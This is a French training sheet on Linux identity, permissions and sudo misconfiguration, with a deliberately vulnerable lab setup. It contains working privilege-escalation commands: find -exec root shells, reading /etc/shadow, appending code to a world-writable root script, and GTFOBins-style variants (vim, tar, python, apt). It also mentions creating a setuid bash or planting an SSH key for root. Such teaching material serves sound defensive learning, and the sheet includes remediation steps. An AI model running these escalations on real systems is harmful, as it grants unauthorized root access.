# 2.2 — Identité et permissions

> Fiche du chapitre 2.2 du module [02 — Linux : Privilege Escalation](README.md).
> Plan complet : [README.md#plan](README.md#plan).

## Objectifs opérationnels

À la fin de cette fiche, je dois être capable de :

1. **Expliquer la décision d'accès** de Linux : quel identifiant est comparé à quel bit, dans quel
   ordre, et pourquoi `root` court-circuite tout.
2. **Lire `sudo -l` comme une politique** et non comme un écran : dire, pour chaque ligne, ce
   qu'elle autorise *concrètement*, y compris ce qu'elle n'avait pas prévu.
3. **Trouver les fichiers qu'un processus privilégié lit ou exécute** et que je peux modifier
   (`find -writable`, `-perm -0002`, `stat`).
4. **Exploiter une délégation `sudo` mal cadrée** — script modifiable, binaire GTFOBins, argument
   non figé — et **expliquer pourquoi** chaque variante fonctionne ou échoue.
5. **Durcir** : règles `sudoers` minimales, permissions par défaut saines, secrets hors de portée.

Sorties mesurées sur un conteneur Debian : utilisateur `openhands` (uid 10001, groupe `sudo`),
`sudo` 1.9.16p2, `umask` 0022.

## Le modèle : quatre identifiants, douze bits, une politique

### Les identifiants d'un processus

Chaque processus porte plusieurs identifiants, et c'est là que tout se joue.

| Identifiant | Rôle | Modifiable par |
| --- | --- | --- |
| **ruid** (real) | qui a lancé le processus | non |
| **euid** (effective) | ce que le noyau utilise pour **décider** des accès | oui, par un binaire setuid ou par `seteuid()` |
| **suid** (saved) | valeur de secours pour revenir en arrière | via `seteuid()` |
| **fsuid** | identité utilisée pour les accès **système de fichiers** | presque toujours égale à euid |

Un binaire ordinaire lancé par moi : ruid = euid = 10001. Un binaire setuid root : ruid = 10001,
euid = 0. C'est la seule différence, mais elle suffit — le noyau ne regarde que l'euid.

```text
$ id
uid=10001(openhands) gid=10001(openhands) groups=10001(openhands),27(sudo)

$ ls -l /usr/bin/sudo
-rwsr-xr-x 1 root root 297144 ... /usr/bin/sudo
```

Le `s` à la place du `x` du propriétaire, c'est le bit setuid. `sudo` est setuid root : c'est
pour cela qu'il peut changer d'identité. Le reste de la sécurité de `sudo` n'est pas dans le
binaire, il est dans **sa politique**.

### La décision d'accès à un fichier

Le noyau compare dans cet ordre :

1. **euid == 0** ? Alors l'accès est accordé (les bits sont ignorés, sauf `noexec` au montage).
2. **euid == propriétaire** ? Alors ce sont les trois bits du propriétaire qui décident.
3. **egid ou un groupe supplémentaire == groupe du fichier** ? Bits de groupe.
4. Sinon, bits « autres ».

D'où la règle qui explique la moitié des faux positifs : **un fichier en 666 dans un répertoire
en 700 est inaccessible** — c'est le répertoire qui bloque, pas le fichier.

```text
$ umask
0022

$ stat -c '%A %a %U:%G %n' /tmp /var/tmp
drwxrwxrwt 1777 root:root /tmp
drwxrwxrwt 1777 root:root /var/tmp
```

`t` final = sticky bit : dans `/tmp`, chacun peut créer, mais seul le propriétaire (ou root) peut
supprimer son fichier. Sans ce bit, n'importe qui effacerait les fichiers des autres — c'est
exactement le bug des répertoires de dépôt en 777 sans sticky.

Le **SGID sur un répertoire** (`drwxrws---`) fait hériter le groupe du répertoire aux fichiers
créés dedans, quel que soit le groupe de l'auteur. Utile pour un répertoire partagé, dangereux
quand il donne l'accès à un groupe privilégié.

### `sudo` : une politique, pas un passe-droit

`sudo` lit `/etc/sudoers` et tout ce que `#includedir /etc/sudoers.d` y ajoute, puis répond à une
question : *cet utilisateur peut-il lancer cette commande, avec cet uid cible, dans ce contexte ?*

```text
$ sudo -n -l
Matching Defaults entries for openhands on runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User openhands may run the following commands on runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj:
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```

Trois `Defaults` méritent un mot : `env_reset` nettoie l'environnement (donc pas de
`LD_PRELOAD` sauvage), `secure_path` impose un `PATH` sûr au processus lancé, `use_pty` alloue un
pseudo-terminal (protège contre certaines attaques de type injection de terminal).

La ligne qui compte est la dernière. `(ALL : ALL) ALL` = n'importe quelle commande, n'importe quel
utilisateur cible, sans restriction. Sur cette machine, l'élévation est déjà acquise.

## Énumération manuelle

### Identité et groupes

```bash
id
getent group sudo
```

```text
$ id
uid=10001(openhands) gid=10001(openhands) groups=10001(openhands),27(sudo)
```

Un groupe comme `sudo`, `wheel`, `docker`, `adm`, `disk`, `lxd` vaut souvent root : appartenir à
`disk` permet de lire le disque brut, donc tous les fichiers. Je note chaque groupe et je me
demande ce qu'il ouvre.

### La politique `sudo`

```bash
sudo -n -l
sudo -l -U autre_utilisateur     # nécessite d'être root ou d'avoir la délégation
```

Un exemple de politique **restreinte**, celle du lab de cette fiche :

```text
$ sudo -l -U stagiaire
Matching Defaults entries for stagiaire on runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty

User stagiaire may run the following commands on runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj:
    (root) NOPASSWD: /usr/bin/find, /opt/privlab22/backup.sh
```

Lecture critique, ligne par ligne :

| Forme de règle | Ce qu'elle autorise vraiment | Risque |
| --- | --- | --- |
| `(root) NOPASSWD: /opt/privlab22/backup.sh` | exécuter **ce fichier** en root, sans mot de passe | si le fichier est modifiable par l'utilisateur, c'est root |
| `(root) NOPASSWD: /usr/bin/find` | lancer `find` en root, **avec n'importe quels arguments** | `-exec` transforme `find` en exécuteur root |
| `(root) NOPASSWD: /usr/bin/systemctl restart app` | redémarrer ce service | dépend de ce que le service lance |
| `(ALL : ALL) ALL` | tout | root, point |
| `(root) ALL, !/usr/bin/su` | tout sauf `su` | la négation ne protège rien : `sh` fait pareil |

Trois pièges reviennent toujours. **Le wildcard** (`/usr/bin/apt *`) autorise des arguments qui
changent le sens de la commande. **L'interpréteur** (`python3`, `perl`, `awk`, `find`, `vim`) est
un exécuteur déguisé. Et **le script modifiable** est le pire des trois, parce qu'il ne se voit
pas dans la règle : sur le papier, c'est un fichier précis.

### Les fichiers modifiables exécutés par plus privilégié

```bash
find / -xdev -type f -perm -0002 2>/dev/null
find /opt /srv /usr/local /var/www -writable -type f 2>/dev/null
find / -xdev -type d -perm -0002 ! -perm -1000 2>/dev/null   # 777 sans sticky
```

Sur un système à jour, la première commande renvoie souvent rien — un conteneur Debian propre en
compte zéro. La troisième est celle qui trouve les vrais problèmes : un répertoire world-writable
sans sticky permet de **remplacer** un fichier (supprimer + recréer), même si le fichier
lui-même n'est pas modifiable.

```bash
stat -c '%A %a %U:%G %n' /opt/privlab22/backup.sh
```

```text
-rwxrwxrwx 777 root:root /opt/privlab22/backup.sh
```

777 sur un script root : tout est dit. Reste à savoir **qui l'exécute** — c'est la question de la
fiche 2.1, et `sudo -l` vient d'y répondre.

## Exploitation pas à pas

### Cas A — le script modifiable derrière `sudo`

La règle autorise `/opt/privlab22/backup.sh`, et ce fichier est en 777. Le chemin est direct :

```bash
sudo -u stagiaire -H bash -lc 'echo "id" >> /opt/privlab22/backup.sh'   # j'écris
sudo -u stagiaire -H bash -lc 'sudo -n /opt/privlab22/backup.sh'        # root exécute
```

```text
sauvegarde terminee
uid=0(root) gid=0(root) groups=0(root)
```

La sortie `sauvegarde terminee` est celle du script ; `id` est ma ligne ajoutée, exécutée en root.
En conditions réelles, j'y mets `cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash`, ou une
clé SSH dans `/root/.ssh/authorized_keys`. Le mécanisme est identique.

```mermaid
flowchart TD
    A["sudo -l : règle sur un chemin"] --> B{"Le fichier est-il<br/>modifiable par moi ?"}
    B -- "non" --> C{"Est-ce un binaire<br/>de GTFOBins ?"}
    B -- "oui" --> D["J'ajoute mon code<br/>au script"]
    D --> E["sudo /chemin/script<br/>exécute mon code en root"]
    C -- "oui" --> F["J'utilise ses options<br/>-exec, --script, :!sh"]
    C -- "non" --> G{"Les arguments<br/>sont-ils libres ?"}
    G -- "oui" --> H["Chercher une option<br/>qui exécute : -exec,<br/>--checkpoint-action, $EDITOR"]
    G -- "non" --> I["Piste fermée :<br/>passer au vecteur suivant"]
    F --> E
    H --> E
```

### Cas B — le binaire autorisé est un exécuteur

`find` n'est pas « un outil de recherche » : c'est un moteur qui lance des commandes. La règle
`NOPASSWD: /usr/bin/find` donne donc root.

```bash
sudo -u stagiaire -H bash -lc 'sudo -n /usr/bin/find / -maxdepth 0 -name / -exec /bin/sh -c "id" \;'
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

Et comme `find` tourne en root, il **lit** ce que root lit :

```bash
sudo -u stagiaire -H bash -lc 'sudo -n /usr/bin/find /etc/shadow -maxdepth 0 -exec /usr/bin/head -c 40 {} \;'
```

```text
root:*:20761:0:99999:7:::
daemon:*:20761
```

Le hash de root est hors de portée (`*` = compte verrouillé ici), mais `head` lisant `/etc/shadow`
montre le principe : l'outil autorisé devient un lecteur universel.

### Cas C — les variantes et leurs limites

| Variante | Condition | Effet |
| --- | --- | --- |
| `sudo vim`, `sudo less`, `sudo man` | binaire autorisé | `:!sh`, `!sh`, `:shell` → shell root |
| `sudo tar -cf /dev/null /tmp --checkpoint-action=exec=sh` | `tar` autorisé | exécution d'une commande pendant l'archivage |
| `sudo python3 -c 'import os; os.system("/bin/sh")'` | interpréteur autorisé | shell root direct |
| `sudo apt-get install -o APT::Update::Pre-Invoke::=sh` | `apt` autorisé | exécution avant installation |
| `sudo -u root -i` | règle `(root) ALL` | shell de connexion root |
| `Defaults env_keep += LD_PRELOAD` | règle `SETENV` ou `env_keep` | préchargement d'une bibliothèque en root |

Ce qui **ne marche pas** :

- `LD_PRELOAD` sur un binaire setuid : le chargeur dynamique l'ignore pour des raisons de
  sécurité, sauf si `sudo` le réautorise explicitement.
- `PATH` détourné sous `sudo` : `secure_path` est là pour ça ; sans lui, un `Defaults` laxiste
  rouvre la porte.
- Les exploits de `sudo` lui-même : la CVE-2021-3156 (Baron Samedit) concerne `sudo` ≤ 1.9.5p1 ;
  la version du lab, 1.9.16p2, est corrigée. Vérifier la version avant de tenter.

## Remédiation

- **Une règle = un besoin.** Pas de wildcard, pas d'interpréteur, pas de script. Si un script doit
  tourner en root, il appartient à root, en 755, et il ne prend aucun argument libre.
- **`sudoedit` plutôt que `sudo vim`.** L'éditeur tourne avec mes droits, l'écriture est faite par
  `sudo` : impossible d'en sortir un shell.
- **Restreindre la cible** : `(root:www-data) /usr/bin/systemctl restart app` limite l'uid et le
  groupe, et `runas` explicite évite les surprises.
- **`Defaults use_pty`, `env_reset`, `secure_path`** sur toutes les machines : trois lignes qui
  suppriment des familles entières d'attaques.
- **Permissions par défaut** : `umask 027` dans `/etc/profile` et les units systemd, aucun fichier
  world-writable, secrets en 600 avec un propriétaire dédié.
- **Revue périodique** : `sudo -l -U` pour chaque compte, comparaison avec la liste des règles
  attendues, et alerte sur l'apparition d'une règle `NOPASSWD` sur un chemin modifiable.

## Lab — la règle `sudo` mal cadrée

**But** : à partir d'un compte non privilégié, obtenir root en exploitant la délégation.

**Mise en place** (conteneur ou VM jetable) :

```bash
sudo rm -rf /opt/privlab22
sudo install -d -m 755 /opt/privlab22
sudo tee /opt/privlab22/backup.sh >/dev/null <<'EOF'
#!/bin/sh
# sauvegarde applicative lancee par sudo (root)
tar czf /var/backups/app.tgz /srv/app 2>/dev/null || true
echo "sauvegarde terminee"
EOF
sudo chmod 777 /opt/privlab22/backup.sh
id -u stagiaire >/dev/null 2>&1 || sudo useradd -m -s /bin/bash stagiaire
echo 'stagiaire ALL=(root) NOPASSWD: /usr/bin/find, /opt/privlab22/backup.sh' | sudo tee /etc/sudoers.d/privesc-lab >/dev/null
sudo chmod 440 /etc/sudoers.d/privesc-lab
sudo visudo -c
```

**Questions**

1. Depuis le compte `stagiaire`, que renvoie `sudo -l` ? Quelles sont les deux commandes
   autorisées, et avec quel utilisateur cible ?
2. Des deux, laquelle donne root **sans modifier de fichier** ? Donnez la commande exacte.
3. Celle qui exige une modification de fichier : pourquoi est-ce possible, alors que le script
   appartient à root ?
4. Quel `Defaults` limite l'exploitation d'une règle sur un binaire, et lequel ne la limite pas ?

<details>
<summary>Correction</summary>

On se place en tant que `stagiaire` (en conteneur, `sudo -u stagiaire -H bash` évite un mot de
passe inexistant) :

```bash
sudo -u stagiaire -H bash -lc 'sudo -n -l'
```

```text
# extrait : le bloc « Matching Defaults entries » est identique à celui ci-dessus
User stagiaire may run the following commands on runtime-zxwyohsoxqgkkorx-5f45d8878d-hnxtj:
    (root) NOPASSWD: /usr/bin/find, /opt/privlab22/backup.sh
```

**Question 2 — `find`, sans rien modifier :**

```bash
sudo -u stagiaire -H bash -lc 'sudo -n /usr/bin/find / -maxdepth 0 -name / -exec /bin/sh -c "id" \;'
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

`find` exécute ce qu'on lui demande via `-exec` ; la règle ne fige pas les arguments, donc la
commande devient une exécution root arbitraire.

**Question 3 — le script, parce qu'il est en 777 :**

```bash
sudo -u stagiaire -H bash -lc 'echo "id" >> /opt/privlab22/backup.sh'
sudo -u stagiaire -H bash -lc 'sudo -n /opt/privlab22/backup.sh'
```

```text
sauvegarde terminee
uid=0(root) gid=0(root) groups=0(root)
```

Le script appartient à root, mais ses permissions autorisent tout le monde en écriture : j'y
ajoute une ligne, `sudo` l'exécute avec euid 0. C'est le classique « sudo sur un script
modifiable ».

**Question 4** — `use_pty` complique les injections de terminal mais n'empêche pas l'exécution
d'une commande arbitraire par `find` ; c'est la **restriction des arguments** (impossible en
`sudoers` classique, il faut un wrapper figé) et le **refus des interpréteurs** qui protègent.
`secure_path` protège contre le détournement de `PATH`, pas contre `-exec`.

**Nettoyage** :

```bash
sudo rm -f /etc/sudoers.d/privesc-lab
sudo rm -rf /opt/privlab22
sudo userdel -r stagiaire 2>/dev/null
```

</details>

## Ce qu'il faut retenir

Linux ne compare qu'un identifiant : l'**euid**, dans un ordre précis (root, propriétaire, groupe,
autres). `sudo` n'est qu'un binaire setuid qui applique une politique ; toute la sécurité est dans
cette politique. Une règle sur un fichier modifiable, sur un interpréteur ou avec des arguments
libres est une élévation en attente.
